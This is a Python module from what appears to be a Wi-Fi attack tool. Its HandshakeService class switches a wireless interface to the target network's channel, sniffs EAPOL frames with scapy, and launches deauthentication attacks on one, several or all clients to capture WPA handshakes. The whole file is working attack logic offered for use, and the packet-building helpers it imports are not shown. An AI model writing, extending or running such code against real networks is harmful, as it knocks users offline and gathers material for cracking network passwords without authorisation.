# SPDX-License-Identifier: GPL-3.0-or-later
import asyncio

from scapy.all import AsyncSniffer, conf

from errors import ServiceException
from models import HandshakeModel
from models.enums import DeauthType
from state import app_state
from utils.network import PacketsBuilder, wifi_packets_callback, wifi_packets_clear
from utils.system import run_command


class HandshakeService():
    # Current target. Mass attack support will be added in future versions.

    def __init__(self):
        self._sniffer : AsyncSniffer | None = None
        self.queue : asyncio.Queue = asyncio.Queue()
        self.deauth_task : asyncio.Task | None = None

    async def start_capture(self, device, attack_type):
        if self._sniffer and self._sniffer.running:
            return 
        network = app_state.current_network
        if not network:
            raise ServiceException(
                code=500,
                detail="selected network required"
            )

        deauth = PacketsBuilder(
            bssid=network.bssid,
            device=device, 
            ssid=network.ssid
        )
        
        self.queue = asyncio.Queue()

        wifi_packets_clear()

        code, _, stderr = await run_command("iw", "dev", device, "set", "channel", str(network.channel))
        if code != 0:
            print(f"cannot change channel {stderr}") 
        
        await asyncio.sleep(0.5)

        loop = asyncio.get_running_loop()
        
        conf.use_pcap = True
        self._sniffer = AsyncSniffer(
            iface=device,
            filter="ether proto 0x888e",
            prn=lambda pkt : wifi_packets_callback(pkt, self.queue, loop),
            store = 0
        )

        self._sniffer.start()

        print("handshake sniffer was started")

        await asyncio.sleep(1)

        match attack_type:
            case DeauthType.ALL:
                self.deauth_task = asyncio.create_task(deauth.kill_all_users())
            case DeauthType.MANY:
                if len(network.clients_mac) > 1:
                    self.deauth_task = asyncio.create_task(deauth.kill_many_users(network.clients_mac))
            case DeauthType.ONE:
                if len(network.clients_mac) == 1:
                    self.deauth_task = asyncio.create_task(deauth.kill_one_user(network.clients_mac[0])) 

        print("deauth packets was sent")
    async def stop_capture(self):
        if self.deauth_task:
            self.deauth_task.cancel()
            try:
                await self.deauth_task
            except asyncio.CancelledError:
                pass

        self.deauth_task = None
        print("Deauth attack task stopped")

        if self._sniffer and self._sniffer.running:
            self._sniffer.stop()
            self._sniffer = None
            print("handshake sniffer was stopped")

    async def stream_results(self):
        while True:
            raw_data = await self.queue.get()
            try:
                msg_type = raw_data.get("type")
                if msg_type == "handshake":
                        validated_model = HandshakeModel(**raw_data)
                        yield validated_model
                elif msg_type == "network_update":
                    pass
                        
            except Exception as e:
                print(f"Validation error: {e}")
            finally:
                self.queue.task_done()
            


    
